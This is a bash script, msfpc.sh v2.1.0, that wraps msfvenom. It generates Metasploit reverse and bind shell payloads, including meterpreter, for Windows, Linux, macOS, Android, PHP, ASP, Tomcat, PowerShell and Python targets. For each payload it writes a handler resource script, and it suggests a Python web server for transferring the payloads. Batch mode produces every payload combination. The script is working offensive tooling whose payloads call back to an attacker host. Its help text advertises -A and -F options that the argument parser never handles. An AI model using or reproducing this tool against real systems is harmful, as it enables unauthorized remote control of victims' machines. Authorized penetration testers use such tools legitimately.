#!/bin/bash
#-Metadata----------------------------------------------------#
#  Filename: msfpc.sh (v2.1.0)           (Update: 2026-03-01) #
#-Info--------------------------------------------------------#
#  Quickly generate Metasploit payloads using msfvenom.       #
#-Author(s)---------------------------------------------------#
#  g0tmilk ~ https://blog.g0tmi1k.com/                        #
#  (Improved by community)                                     #
#-Operating System--------------------------------------------#
#  Designed for & tested on: Kali Linux & macOS               #
#-Licence-----------------------------------------------------#
#  MIT License ~ http://opensource.org/licenses/MIT           #
#-------------------------------------------------------------#

set -euo pipefail  # Strict mode – comment out if it causes issues

#--- Constants ------------------------------------------------#
readonly SCRIPT_NAME="MSFPC"
readonly SCRIPT_VERSION="v2.1.0"

#--- Colours --------------------------------------------------#
RED="\033[01;31m"
GREEN="\033[01;32m"
YELLOW="\033[01;33m"
BLUE="\033[01;34m"
BOLD="\033[01;01m"
RESET="\033[00m"

#--- Defaults -------------------------------------------------#
OUTPATH="$(pwd)/"          # Can be overridden with -o
PORT="443"
VERBOSE=false
BATCH=false
LOOP=false
HELP=false
DOMAIN=false
DARWIN=false
SUCCESS=false
# custom overrides (shellcode, architecture, format)
CUSTOM_ARCH=""       # e.g. x86, x64
CUSTOM_FORMAT=""     # override msfvenom -f output format (c, python, raw, etc)
#--- Helper functions -----------------------------------------#
log_info() {
    echo -e " ${YELLOW}[i]${RESET} $*"
}

log_success() {
    echo -e " ${GREEN}[+]${RESET} $*"
}

log_error() {
    echo -e " ${RED}[!]${RESET} $*" >&2
}

log_heading() {
    echo -e " ${BLUE}[*]${RESET} $*"
}

die() {
    log_error "$1"
    exit "${2:-1}"
}

#--- Check environment ----------------------------------------#
check_requirements() {
    if [[ "$(uname)" != "Linux" && "$(uname)" != "Darwin" ]]; then
        die "Unsupported OS. Only Linux and macOS are supported."
    fi
    if [[ "$(uname)" == "Darwin" ]]; then
        DARWIN=true
    fi
    if ! command -v msfvenom &>/dev/null; then
        die "msfvenom not found. Please install Metasploit."
    fi
    if [[ ! -d "$OUTPATH" || ! -w "$OUTPATH" ]]; then
        die "Output directory '$OUTPATH' does not exist or is not writable."
    fi
}

#--- Get local IPs and interfaces ----------------------------#
get_local_ips() {
    local ifaces=()
    local ips=()
    if [[ "$DARWIN" == true ]]; then
        # macOS
        ifaces=( $(ifconfig -l -u 2>/dev/null | tr ' ' '\n') )
        for iface in "${ifaces[@]}"; do
            ip=$(ifconfig "$iface" 2>/dev/null | awk '/inet / {print $2}')
            [[ -n "$ip" ]] && ips+=("$ip")
        done
    else
        # Linux
        ifaces=( $(awk -F':' '/:/ {print $1}' /proc/net/dev 2>/dev/null) )
        for iface in "${ifaces[@]}"; do
            ip=$(ip -4 addr show "$iface" 2>/dev/null | awk '/inet / {print $2}' | cut -d/ -f1)
            [[ -n "$ip" ]] && ips+=("$ip")
        done
    fi
    # Return as two arrays (global variables)
    IFACES=("${ifaces[@]}")
    IPS=("${ips[@]}")
}

#--- Get WAN IP -----------------------------------------------#
get_wan_ip() {
    local wan=""
    if command -v curl &>/dev/null; then
        wan=$(curl -s --max-time 3 http://ipinfo.io/ip 2>/dev/null || true)
    elif command -v wget &>/dev/null; then
        wan=$(wget -U 'curl' --connect-timeout 3 -qO- http://ipinfo.io/ip 2>/dev/null || true)
    fi
    echo "$wan"
}

#--- Validate IPv4 --------------------------------------------#
is_ipv4() {
    local ip=$1
    if [[ $ip =~ ^([0-9]{1,3})\.([0-9]{1,3})\.([0-9]{1,3})\.([0-9]{1,3})$ ]]; then
        for octet in "${BASH_REMATCH[@]:1}"; do
            (( octet <= 255 )) || return 1
        done
        return 0
    fi
    return 1
}

#--- Interactive IP menu --------------------------------------#
select_ip() {
    local ifaces=("${IFACES[@]}")
    local ips=("${IPS[@]}")
    local wan_ip=$(get_wan_ip)
    echo ""
    log_info "Available network interfaces:"
    local i=1
    for idx in "${!ifaces[@]}"; do
        echo "  ${GREEN}$i${RESET}) ${BLUE}${ifaces[$idx]}${RESET} - ${YELLOW}${ips[$idx]:-UNKNOWN}${RESET}"
        ((i++))
    done
    if [[ -n "$wan_ip" ]]; then
        echo "  ${GREEN}$i${RESET}) ${BLUE}wan${RESET} - ${YELLOW}$wan_ip${RESET}"
    fi
    local choice
    while true; do
        read -p " [?] Select 1-$i, interface name, or IP address: " choice
        # Check if it's a known interface
        for idx in "${!ifaces[@]}"; do
            if [[ "$choice" == "${ifaces[$idx]}" ]]; then
                IP="${ips[$idx]}"
                return
            fi
        done
        # Check if it's "wan"
        if [[ -n "$wan_ip" && "$choice" == "wan" ]]; then
            IP="$wan_ip"
            return
        fi
        # Check if it's a number
        if [[ "$choice" =~ ^[0-9]+$ ]] && (( choice >= 1 && choice <= ${#ifaces[@]} )); then
            IP="${ips[$((choice-1))]}"
            return
        fi
        if [[ -n "$wan_ip" && "$choice" =~ ^[0-9]+$ ]] && (( choice == ${#ifaces[@]}+1 )); then
            IP="$wan_ip"
            return
        fi
        # Check if it's a valid IP
        if is_ipv4 "$choice"; then
            IP="$choice"
            return
        fi
        # Otherwise treat as domain
        if [[ "$choice" =~ [a-zA-Z] ]]; then
            IP="$choice"
            DOMAIN=true
            return
        fi
        log_error "Invalid selection. Try again."
    done
}

#--- Generate payload -----------------------------------------#
generate_payload() {
    local type="$1"
    local ip="$2"
    local port="$3"
    local shell="$4"
    local direction="$5"
    local stage="$6"
    local method="$7"
    local encoder="$8"
    local ext="$9"
    local format="${10}"
    local platform="${11}"
    local arch="${12}"

    local payload_name
    local stage_sep="/"
    [[ "$stage" == "stageless" ]] && stage_sep="_"
    payload_name="${platform:+$platform/}${shell}${stage_sep}${direction}_${method}"

    # For some types, platform is part of payload, adjust
    if [[ "$type" == "android" ]]; then
        payload_name="android/${shell}${stage_sep}${direction}_${method}"
    elif [[ "$type" == "java" || "$type" == "tomcat" ]]; then
        payload_name="java/${shell}${stage_sep}${direction}_${method}"
    elif [[ "$type" == "php" ]]; then
        payload_name="php/${shell}${stage_sep}${direction}_${method}"
    elif [[ "$type" == "python" ]]; then
        payload_name="python/${shell}${stage_sep}${direction}_${method}"
    fi

    # ensure architecture tag is inserted even after special-case adjustments
    if [[ -n "$arch" && "$arch" != "x86" && "$arch" != "cmd" && "$arch" != "dalvik" && "$arch" != "java" && "$arch" != "python" && "$arch" != "php" ]]; then
        case "$arch" in
            x64|x86_64|amd64) arch_tag="x64" ;;
            *) arch_tag="$arch" ;;
        esac
        if [[ -n "$platform" ]]; then
            payload_name="${platform}/${arch_tag}/${payload_name#${platform}/}"
        else
            payload_name="${arch_tag}/${payload_name}"
        fi
    fi

    local filename="${OUTPATH}${type}-${shell}-${stage}-${direction}-${method}-${port}.${ext}"
    local rcfilename="${OUTPATH}${type}-${shell}-${stage}-${direction}-${method}-${port}.rc"

    # Build msfvenom command arguments
    local args=(-p "$payload_name" -f "$format")
    [[ -n "$platform" ]] && args+=(--platform "$platform")
    [[ -n "$arch" ]] && args+=(-a "$arch")
    [[ -n "$encoder" ]] && args+=(-e "$encoder")
    [[ "$direction" == "reverse" ]] && args+=("LHOST=$ip")
    args+=("LPORT=$port")

    log_info "Generating: $type $shell $stage $direction $method on port $port"
    [[ "$VERBOSE" == true ]] && echo -e "   Command: msfvenom ${args[*]} > '$filename'"

    # Create temp file for stderr
    local tmp_err
    tmp_err=$(mktemp)
    # Run msfvenom
    if ! msfvenom "${args[@]}" > "$filename" 2>"$tmp_err"; then
        log_error "msfvenom failed. Error output:"
        cat "$tmp_err" >&2
        rm -f "$tmp_err"
        return 1
    fi
    rm -f "$tmp_err"

    if [[ ! -s "$filename" ]]; then
        log_error "Generated file is empty. Removing."
        rm -f "$filename"
        return 1
    fi

    chmod +x "$filename" 2>/dev/null || true   # Ignore errors for non-executable files

    # Create handler resource script
    local host_var="LHOST"
    [[ "$direction" == "bind" ]] && host_var="RHOST"
    cat > "$rcfilename" <<EOF
# Metasploit handler for $payload_name
use exploit/multi/handler
set PAYLOAD $payload_name
set $host_var $ip
set LPORT $port
set ExitOnSession false
run -j
EOF

    log_success "Payload created: $filename"
    log_info "Handler: $rcfilename"
    log_info "Run: msfconsole -q -r '$rcfilename'"

    if [[ "$VERBOSE" == true ]]; then
        file_info=$(file -b "$filename" 2>/dev/null || echo "unknown")
        size=$(du -h "$filename" 2>/dev/null | cut -f1)
        md5=$(openssl md5 "$filename" 2>/dev/null | awk '{print $2}')
        sha1=$(openssl sha1 "$filename" 2>/dev/null | awk '{print $2}')
        echo "   Type: $file_info"
        echo "   Size: $size"
        echo "   MD5:  $md5"
        echo "   SHA1: $sha1"
    fi
    SUCCESS=true
}

#--- Help -----------------------------------------------------#
show_help() {
    cat <<EOF
${BLUE}${SCRIPT_NAME} ${SCRIPT_VERSION}${RESET}
Usage: $0 <TYPE> [IP] [PORT] [OPTIONS]

<TYPE>:
  apk, asp, aspx, bash, java, linux, osx, perl, php, powershell, python, tomcat, windows

[IP] can be an IP address, interface name (eth0), "wan", or domain.
[PORT] defaults to 443.

Options (can appear in any order):
  -c, --cmd               Generate command shell (instead of meterpreter)
  -m, --meterpreter       Generate meterpreter shell (default)
  -b, --bind              Use bind payload (default reverse)
  -r, --reverse           Use reverse payload
  -s, --staged            Use staged payload (default for most)
      --stageless         Use stageless payload
  -t, --tcp               Use TCP transport (default)
      --http              Use HTTP transport
      --https             Use HTTPS transport
  -f, --find-port         Use find_port transport (allports)
  -e, --encoder <enc>     Specify encoder (e.g., x86/shikata_ga_nai)
  -A, --arch <arch>       Specify payload architecture (x86, x64, etc.)
  -F, --format <format>   Override msfvenom output format (c, python, raw, etc.)
  -o, --output <dir>      Output directory (default current)
  -a, --batch             Generate all possible combinations
  -l, --loop              Generate one of each TYPE
  -v, --verbose           Verbose output
  -h, --help              Show this help

Examples:
  $0 windows 192.168.1.10 4444
  $0 linux eth0 8080 --stageless --cmd
  $0 wan --batch
  $0 windows 10.0.0.1 -A x64 -F c      # 64-bit Windows shellcode
  $0 linux 127.0.0.1 -A x64 -F raw     # raw x64 Linux shellcode
EOF
    exit 0
}

#--- Main -----------------------------------------------------#
main() {
    log_heading "${SCRIPT_NAME} ${SCRIPT_VERSION}"

    # Check requirements early
    check_requirements
    get_local_ips

    # Parse arguments
    local args=("$@")
    local positional=()
    local type=""
    local ip=""
    local port="$PORT"
    local shell="meterpreter"          # default
    local direction="reverse"          # default
    local stage="staged"                # default (will be overridden per type)
    local method="tcp"                  # default
    local encoder=""
    local batch=false
    local loop=false
    local verbose=false
    local help=false

    # First pass: extract long options and flags
    local i=0
    while [[ $i -lt ${#args[@]} ]]; do
        arg="${args[$i]}"
        case "$arg" in
            --cmd|-c) shell="shell" ;;
            --meterpreter|-m) shell="meterpreter" ;;
            --bind|-b) direction="bind" ;;
            --reverse|-r) direction="reverse" ;;
            --staged|-s) stage="staged" ;;
            --stageless) stage="stageless" ;;
            --tcp|-t) method="tcp" ;;
            --http) method="http" ;;
            --https) method="https" ;;
            --find-port|-f) method="find_port" ;;
            --encoder|-e) encoder="${args[$((i+1))]}"; ((i++)) ;;
            --output|-o) OUTPATH="${args[$((i+1))]}"; ((i++)); [[ ! -d "$OUTPATH" ]] && mkdir -p "$OUTPATH"; OUTPATH="$(cd "$OUTPATH" && pwd)/" ;;
            --batch|-a) batch=true ;;
            --loop|-l) loop=true ;;
            --verbose|-v) verbose=true ;;
            --help|-h) help=true ;;
            --*) die "Unknown option: $arg" ;;
            *) positional+=("$arg") ;;   # Positional arguments
        esac
        ((i++))
    done

    VERBOSE=$verbose
    BATCH=$batch
    LOOP=$loop
    HELP=$help

    # Show help
    if [[ "$HELP" == true ]]; then
        show_help
    fi

    # Process positional arguments
    # First positional: TYPE
    if [[ ${#positional[@]} -gt 0 ]]; then
        type="${positional[0],,}"   # lowercase
    fi
    # Second positional: IP
    if [[ ${#positional[@]} -gt 1 ]]; then
        ip="${positional[1]}"
    fi
    # Third positional: PORT
    if [[ ${#positional[@]} -gt 2 ]] && [[ "${positional[2]}" =~ ^[0-9]+$ ]]; then
        port="${positional[2]}"
    fi

    # If IP not provided, launch menu
    if [[ -z "$ip" && -n "$type" && "$BATCH" == false && "$LOOP" == false ]]; then
        select_ip
    fi

    # If IP is an interface name, resolve it
    if [[ -n "$ip" ]]; then
        for idx in "${!IFACES[@]}"; do
            if [[ "$ip" == "${IFACES[$idx]}" ]]; then
                ip="${IPS[$idx]}"
                break
            fi
        done
        # Check if it's "wan"
        if [[ "$ip" == "wan" ]]; then
            wan=$(get_wan_ip)
            if [[ -n "$wan" ]]; then
                ip="$wan"
            else
                die "Could not determine WAN IP."
            fi
        fi
        # Validate IP or assume domain
        if ! is_ipv4 "$ip" && [[ "$ip" != *.* ]]; then
            die "Invalid IP address or domain: $ip"
        fi
        if ! is_ipv4 "$ip"; then
            DOMAIN=true
        fi
    fi

    # Validate port
    if [[ "$port" -lt 1 || "$port" -gt 65535 ]]; then
        die "Port must be between 1 and 65535."
    fi

    # Validate output directory
    if [[ ! -d "$OUTPATH" || ! -w "$OUTPATH" ]]; then
        die "Output directory '$OUTPATH' does not exist or is not writable."
    fi

    # Batch / Loop modes
    if [[ "$BATCH" == true || "$LOOP" == true ]]; then
        # Generate combinations
        local shells=("meterpreter" "shell")
        local directions=("reverse" "bind")
        local stages=("staged" "stageless")
        local methods=("tcp" "http" "https" "find_port")
        local types=("apk" "asp" "aspx" "bash" "java" "linux" "osx" "perl" "php" "powershell" "python" "tomcat" "windows")

        # For loop, we only generate one per type with defaults
        if [[ "$LOOP" == true ]]; then
            for t in "${types[@]}"; do
                # Use defaults for each type (will be set in the case block)
                generate_for_type "$t" "$ip" "$port" "" "" "" "" "$encoder"
            done
        else
            # Batch: all combinations
            for t in "${types[@]}"; do
                for s in "${shells[@]}"; do
                    for d in "${directions[@]}"; do
                        for st in "${stages[@]}"; do
                            for m in "${methods[@]}"; do
                                # Skip incompatible combos (will be caught later)
                                generate_for_type "$t" "$ip" "$port" "$s" "$d" "$st" "$m" "$encoder"
                            done
                        done
                    done
                done
            done
        fi
        exit 0
    fi

    # Single payload generation
    if [[ -z "$type" ]]; then
        die "No TYPE specified. Use -h for help."
    fi

    generate_for_type "$type" "$ip" "$port" "$shell" "$direction" "$stage" "$method" "$encoder"
}

#--- Generate for a specific type (handles defaults & compat) -#
generate_for_type() {
    local type="$1"
    local ip="$2"
    local port="$3"
    local shell="$4"
    local direction="$5"
    local stage="$6"
    local method="$7"
    local encoder="$8"

    # Defaults per type
    local platform="" arch="" ext="" format=""
    case "$type" in
        apk|android)
            type="android"
            platform="android"
            arch="dalvik"
            ext="apk"
            format="apk"
            [[ -z "$shell" ]] && shell="meterpreter"
            [[ -z "$stage" ]] && stage="stageless"   # stageless default for android
            [[ -z "$method" ]] && method="tcp"
            # find_port becomes allports
            [[ "$method" == "find_port" ]] && method="allports"
            ;;
        asp)
            platform="windows"
            arch="x86"
            ext="asp"
            format="asp"
            [[ -z "$shell" ]] && shell="meterpreter"
            [[ -z "$stage" ]] && stage="staged"
            [[ -z "$method" ]] && method="tcp"
            [[ "$method" == "find_port" ]] && method="allports"
            # Stageless meterpreter too large for ASP
            if [[ "$stage" == "stageless" && "$shell" == "meterpreter" ]]; then
                log_error "Stageless meterpreter ASP payload exceeds Metasploit size limit. Skipping."
                return 1
            fi
            ;;
        aspx)
            platform="windows"
            arch="x86"
            ext="aspx"
            format="aspx"
            [[ -z "$shell" ]] && shell="meterpreter"
            [[ -z "$stage" ]] && stage="staged"
            [[ -z "$method" ]] && method="tcp"
            [[ "$method" == "find_port" ]] && method="allports"
            ;;
        bash|sh)
            type="bash"
            platform="unix"
            arch="cmd"
            ext="sh"
            format="raw"
            [[ -z "$shell" ]] && shell="shell"
            [[ -z "$stage" ]] && stage="staged"
            [[ -z "$method" ]] && method="tcp"
            # Bash only supports reverse staged shell
            if [[ "$shell" != "shell" ]] || [[ "$stage" != "staged" ]] || [[ "$direction" != "reverse" ]] || [[ "$method" != "tcp" ]]; then
                log_error "Bash only supports staged reverse shell over TCP. Skipping."
                return 1
            fi
            ;;
        java|jsp)
            type="java"
            platform="java"
            arch="java"
            ext="jsp"
            format="raw"
            [[ -z "$shell" ]] && shell="meterpreter"
            [[ -z "$stage" ]] && stage="staged"
            [[ -z "$method" ]] && method="tcp"
            # No stageless meterpreter for java
            if [[ "$stage" == "stageless" && "$shell" == "meterpreter" ]]; then
                log_error "Stageless meterpreter not available for Java. Skipping."
                return 1
            fi
            ;;
        linux|lin|elf)
            type="linux"
            platform="linux"
            arch="x86"
            ext="elf"
            format="elf"
            [[ -z "$shell" ]] && shell="shell"
            [[ -z "$stage" ]] && stage="staged"
            [[ -z "$method" ]] && method="tcp"
            # No stageless meterpreter for linux x86
            if [[ "$stage" == "stageless" && "$shell" == "meterpreter" ]]; then
                log_error "Stageless meterpreter not available for Linux x86. Skipping."
                return 1
            fi
            ;;
        osx|macho)
            type="osx"
            platform="osx"
            arch="x86"
            ext="macho"
            format="macho"
            [[ -z "$shell" ]] && shell="shell"
            [[ -z "$stage" ]] && stage="stageless"
            [[ -z "$method" ]] && method="tcp"
            # Only stageless shell available
            if [[ "$shell" != "shell" ]] || [[ "$stage" != "stageless" ]]; then
                log_error "OSX only supports stageless shell. Skipping."
                return 1
            fi
            ;;
        perl|pl)
            type="perl"
            platform="unix"
            arch="cmd"
            ext="pl"
            format="raw"
            [[ -z "$shell" ]] && shell="shell"
            [[ -z "$stage" ]] && stage="staged"
            [[ -z "$method" ]] && method="tcp"
            # Only staged shell reverse tcp
            if [[ "$shell" != "shell" ]] || [[ "$stage" != "staged" ]] || [[ "$direction" != "reverse" ]] || [[ "$method" != "tcp" ]]; then
                log_error "Perl only supports staged reverse shell over TCP. Skipping."
                return 1
            fi
            ;;
        php)
            platform="php"
            arch="php"
            ext="php"
            format="raw"
            [[ -z "$shell" ]] && shell="meterpreter"
            [[ -z "$stage" ]] && stage="staged"
            [[ -z "$method" ]] && method="tcp"
            # Only meterpreter
            if [[ "$shell" != "meterpreter" ]]; then
                log_error "PHP only supports meterpreter payloads. Skipping."
                return 1
            fi
            ;;
        powershell|ps1)
            type="windows"
            platform="windows"
            arch="x86"
            ext="ps1"
            format="ps1"
            [[ -z "$shell" ]] && shell="meterpreter"
            [[ -z "$stage" ]] && stage="stageless"
            [[ -z "$method" ]] && method="tcp"
            [[ "$method" == "find_port" ]] && method="allports"
            ;;
        python|py)
            type="python"
            platform="python"
            arch="python"
            ext="py"
            format="raw"
            [[ -z "$shell" ]] && shell="meterpreter"
            [[ -z "$stage" ]] && stage="staged"
            [[ -z "$method" ]] && method="tcp"
            # Compatibility checks
            if [[ "$stage" == "staged" && "$shell" == "shell" ]]; then
                log_error "Staged shell not available for Python. Skipping."
                return 1
            fi
            if [[ "$stage" == "stageless" && "$shell" == "meterpreter" ]]; then
                log_error "Stageless meterpreter not available for Python. Skipping."
                return 1
            fi
            if [[ "$stage" == "stageless" && "$direction" == "bind" ]]; then
                log_error "Stageless bind not available for Python. Skipping."
                return 1
            fi
            ;;
        tomcat|war)
            type="tomcat"
            platform="java"
            arch="x86"
            ext="war"
            format="war"
            [[ -z "$shell" ]] && shell="meterpreter"
            [[ -z "$stage" ]] && stage="staged"
            [[ -z "$method" ]] && method="tcp"
            if [[ "$stage" == "stageless" && "$shell" == "meterpreter" ]]; then
                log_error "Stageless meterpreter not available for Tomcat. Skipping."
                return 1
            fi
            if [[ "$method" == "find_port" ]]; then
                log_error "find_port not available for Tomcat. Skipping."
                return 1
            fi
            ;;
        windows|win|exe|dll|srv)
            type="windows"
            platform="windows"
            arch="x86"
            [[ -z "$shell" ]] && shell="meterpreter"
            [[ -z "$stage" ]] && stage="staged"
            [[ -z "$method" ]] && method="tcp"
            [[ "$method" == "find_port" ]] && method="allports"
            # Determine format and extension
            case "${type,,}" in
                dll) ext="dll"; format="dll" ;;
                srv|exe-service) ext="exe"; format="exe-service" ;;
                *) ext="exe"; format="exe" ;;
            esac
            ;;
        *)
            die "Unknown type: $type"
            ;;
    esac

    # Apply custom architecture or format overrides if requested
    if [[ -n "$CUSTOM_ARCH" ]]; then
        arch="$CUSTOM_ARCH"
    fi

    if [[ -n "$CUSTOM_FORMAT" ]]; then
        format="$CUSTOM_FORMAT"
        case "$format" in
            c) ext="c" ;;
            python) ext="py" ;;
            ruby) ext="rb" ;;
            perl) ext="pl" ;;
            raw) ext="bin" ;;
            *) ext="$format" ;;
        esac
    fi

    # If IP is missing in single mode, interactive menu
    if [[ -z "$ip" && "$BATCH" == false && "$LOOP" == false ]]; then
        select_ip
    fi
    if [[ -z "$ip" ]]; then
        log_error "No IP address specified."
        return 1
    fi

    # Direction: if not reverse, only tcp allowed
    if [[ "$direction" != "reverse" && "$method" != "tcp" ]]; then
        log_error "Non-reverse payloads only support TCP method."
        return 1
    fi

    # Generate
    generate_payload "$type" "$ip" "$port" "$shell" "$direction" "$stage" "$method" "$encoder" "$ext" "$format" "$platform" "$arch"
}

#--- Run main ------------------------------------------------#
main "$@"

if [[ "$SUCCESS" == true ]]; then
    echo ""
    log_info "Quick web server for file transfer: python3 -m http.server 8080"
    log_heading "Done!"
fi
exit 0